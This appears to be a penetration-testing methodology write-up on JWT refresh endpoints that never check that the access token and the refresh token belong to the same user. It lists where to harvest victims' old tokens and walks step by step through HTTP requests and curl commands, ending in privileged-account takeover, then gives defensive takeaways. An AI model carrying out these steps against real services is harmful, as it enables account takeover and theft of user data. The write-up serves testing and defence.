# JWT Refresh Token Cross-User Binding Bypass

## Overview

Some JWT refresh flows validate each token individually for cryptographic integrity but do not verify that refresh token and access token belong to same user. Attacker who obtains any JWT access token for victim — even expired one — can pair it with their own valid refresh token to receive fresh access token issued for victim's account. Because JWT signatures remain mathematically valid after expiration, old or leaked tokens remain useful indefinitely for this attack.

## Indicators of Vulnerability

- `/auth/refresh` (or equivalent) endpoint accepts both `Authorization` header and `refresh_token` body parameter without validating their ownership relationship
- Swapping refresh token from one test account with another's access token does not produce error
- server response to cross-user refresh attempt returns valid access token than 401/403
- authorization server stores no binding between refresh tokens and their associated access tokens or user IDs
- Expired access tokens are accepted in `Authorization` header of refresh endpoint

## Exploitation Methodology

### Step 1: Obtain victim's access token

Acquire any JWT access token belonging to victim. Expired tokens are acceptable because signature remains cryptographically valid regardless of expiration timestamp. Sources include:

- Logs or analytics systems that capture authorization headers
- Browser history, shared sessions, or exported network captures
- JWT tokens returned in API responses that were not intended to be stored
- Tokens shared in chat, email, or error reports

### Step 2: Confirm token belongs to victim

Decode JWT payload (no key needed — payload is base64url-encoded, not encrypted):

```bash
# Decode JWT payload without verification:
echo "<ACCESS_TOKEN>" | cut -d'.' -f2 | base64 -d 2>/dev/null | jq .
# Verify the sub/email/uid field identifies the victim account
```

### Step 3: Attempt cross-user token refresh

Use victim's access token in Authorization header with attacker's own refresh token in body:

```http
POST /auth/refresh HTTP/1.1
Host: auth.target.example.com
Content-Type: application/json
Authorization: Bearer VICTIM_EXPIRED_ACCESS_TOKEN

{"refresh_token":"ATTACKER_OWN_REFRESH_TOKEN"}
```

### Step 4: Receive victim's fresh access token

Vulnerable server returns new access token for victim's account:

```json
{
  "code": 0,
  "data": {
    "access_token": "NEW_VICTIM_ACCESS_TOKEN",      // Issued for victim's account
    "access_token_expiration": "2024-01-01T00:00:00Z",
    "refresh_token": "NEW_REFRESH_TOKEN"            // Also for victim's account
  }
}
```

### Step 5: Use token to access victim's account

```http
GET /api/v1/account/profile HTTP/1.1
Host: api.target.example.com
Authorization: Bearer NEW_VICTIM_ACCESS_TOKEN
```

## Example Requests and Responses

**Baseline — correct refresh (same user):**

```http
POST /auth/refresh HTTP/1.1
Host: auth.target.example.com
Content-Type: application/json
Authorization: Bearer ACCOUNT_A_ACCESS_TOKEN

{"refresh_token":"ACCOUNT_A_REFRESH_TOKEN"}

HTTP/1.1 200 OK
{"access_token":"NEW_A_TOKEN", "refresh_token":"NEW_A_REFRESH"}
# Expected behavior: succeeds because tokens belong to the same user
```

**Attack — cross-user refresh:**

```http
POST /auth/refresh HTTP/1.1
Host: auth.target.example.com
Content-Type: application/json
Authorization: Bearer ACCOUNT_B_ACCESS_TOKEN    // Victim's token (may be expired)

{"refresh_token":"ACCOUNT_A_REFRESH_TOKEN"}     // Attacker's refresh token

HTTP/1.1 200 OK
{"access_token":"NEW_B_TOKEN", "refresh_token":"NEW_B_REFRESH"}
# Vulnerable: server issued Account B's token using Account A's refresh token
# Server validated each token individually but did not check user binding
```

**Expected secure response:**

```http
HTTP/1.1 401 Unauthorized
{"error":"token_mismatch","message":"Refresh token does not match the provided access token"}
```

## Validation and Impact Demonstration

**CONFIRM:** Using two controlled test accounts (and B):

```bash
# Normal refresh for Account A (should succeed):
curl -X POST https://auth.target.example.com/auth/refresh \
  -H "Authorization: Bearer ACCOUNT_A_ACCESS_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"refresh_token":"ACCOUNT_A_REFRESH_TOKEN"}'

# Cross-user refresh (should fail — returns 401 if secure):
curl -X POST https://auth.target.example.com/auth/refresh \
  -H "Authorization: Bearer ACCOUNT_A_ACCESS_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"refresh_token":"ACCOUNT_B_REFRESH_TOKEN"}'

# If the second request returns HTTP 200 with a valid token, the bypass is confirmed.
# Decode the returned access_token to confirm which user it was issued for:
echo "<RETURNED_TOKEN>" | cut -d'.' -f2 | base64 -d 2>/dev/null | jq '{sub,email,uid}'
```

**EXPLOIT:** Obtain any historical access token for privileged account (admin, support, billing). Use it with your own refresh token to receive fresh privileged access token. Apply token to API endpoints requiring elevated permissions.

**POC progression:**
1. Log in as attacker → capture `ATTACKER_REFRESH_TOKEN`
2. Obtain `VICTIM_ACCESS_TOKEN` (expired acceptable)
3. POST to `/auth/refresh` with victim's token in header, attacker's refresh in body
4. Receive `NEW_VICTIM_TOKEN`
5. Decode `NEW_VICTIM_TOKEN` — sub/email field identifies victim
6. Call `/api/v1/admin` with `NEW_VICTIM_TOKEN` → administrative access confirmed

## Key Takeaways

- Expired JWT access tokens retain valid cryptographic signatures. Expiration claim is semantic constraint enforced by application, not by signature itself. Any system that accepts expired tokens for any purpose (such as refresh endpoint) must still perform full authorization checks on them.
- authorization server must store and validate relationship between refresh token and its bound user (or bound access token) server-side. Client-side or cryptographic binding alone is insufficient unless binding is verified during exchange.
- One-time-use refresh tokens mitigate replay but do not address cross-user binding issue unless redemption also checks user identity consistency.
- This is common JWT implementation flaw — always test cross-user token binding by creating two accounts and swapping tokens during refresh flow.
- Severity: **P1** (account takeover) — attacker with single refresh token and any victim access token can permanently maintain access to victim's account by continuously refreshing.
